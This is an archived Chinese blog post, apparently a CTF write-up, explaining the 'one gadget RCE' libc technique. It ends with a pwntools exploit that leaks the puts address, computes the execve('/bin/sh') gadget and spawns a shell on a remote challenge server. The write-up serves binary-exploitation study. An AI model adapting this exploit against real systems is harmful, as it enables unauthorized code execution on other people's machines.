---
title: One gadget rce // Swings' Blog 浮生若梦
author: Swing
blog_name: Swings' Blog 浮生若梦
blog_url: https://bestwing.me/
source_url: https://bestwing.me/one-gadget-rce.html
published_at: '2016-12-29'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: 前几天做警长他们校赛的pwn 学到了一个新的东西
license: 版权归原作者所有
content_hash: sha256:62d0cf92d1cd413adc5aaaf58a4dfc0f83ac0fdd337fd0e880633d383c547282
---

> **原文标题**：One gadget rce // Swings' Blog 浮生若梦
> **作者 / 博客**：Swing（[Swings' Blog 浮生若梦](https://bestwing.me/)）
> **原文链接**：<https://bestwing.me/one-gadget-rce.html>
> **发布日期**：2016-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BEGIN_PAYLOAD20161230

An execve([“/bin/sh”]) gadget,or similar,would be useful

[![](./images/01.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/onegadget-01.png)

[![](./images/02.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/one-gadget-02.png)

上面两图，是我在谷歌学习的时候搜到的内容，在我的理解中，就是在linux下，某些libc中有一个地址，上面的内容是execve([“/bin/sh”]),这意味着，如果我能溢出，并覆盖到这个gadget的地址，那么我很容易就可以getshell了。

在IDA中，我们通过搜索字符串，/bin/sh可以找到如下图的内容，这就是one gadget rce，

[![](./images/03.png)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/one-gadget-03.png)

从汇编来看，我们可以找到他的地址
[![](./images/04.png)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/onegadget-02.png)

上文，我们得知了一个getshell的小技巧，现在，我们来分析一下题目。

[![](./images/05.png)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/onegadget-03.png)
思路是这样的，首先，发送，我们需要去leak的地址的got，printf会帮我们读到他的地址，之后，我们只需要取值，然后去leak one gadget rce，计算他在内存中的地址，就能getshell了。
exp如下：

```py
# -*-coding:utf-8-*-
#python2

from pwn import *

#context.log_level = "debug"
puts_addr = 0x000000000006FD60
binsh_addr = 0x00000000000E66BD
r = remote("59.110.6.128", 10086)#pwn
#r = process("./oneshot")

r.sendline(str(0x600AD8))
r.recvuntil("Value: ")
data = r.recvuntil("\n").replace("\n","")
puts_addr = int(data,16)
print "[*] puts addr:{0}".format(hex(puts_addr))
one_shot_rce = puts_addr - 0x00000000006fd60 + 0x00000000000E66BD  #one gadget rce addr
r.sendline(str(one_shot_rce))
r.interactive()
```

参考：
<https://www.yumpu.com/en/document/view/37809267/dragons-ctf/37>
题目链接：
<http://pan.baidu.com/s/1qYjMJVY>

EOFCHECKSUM_OK
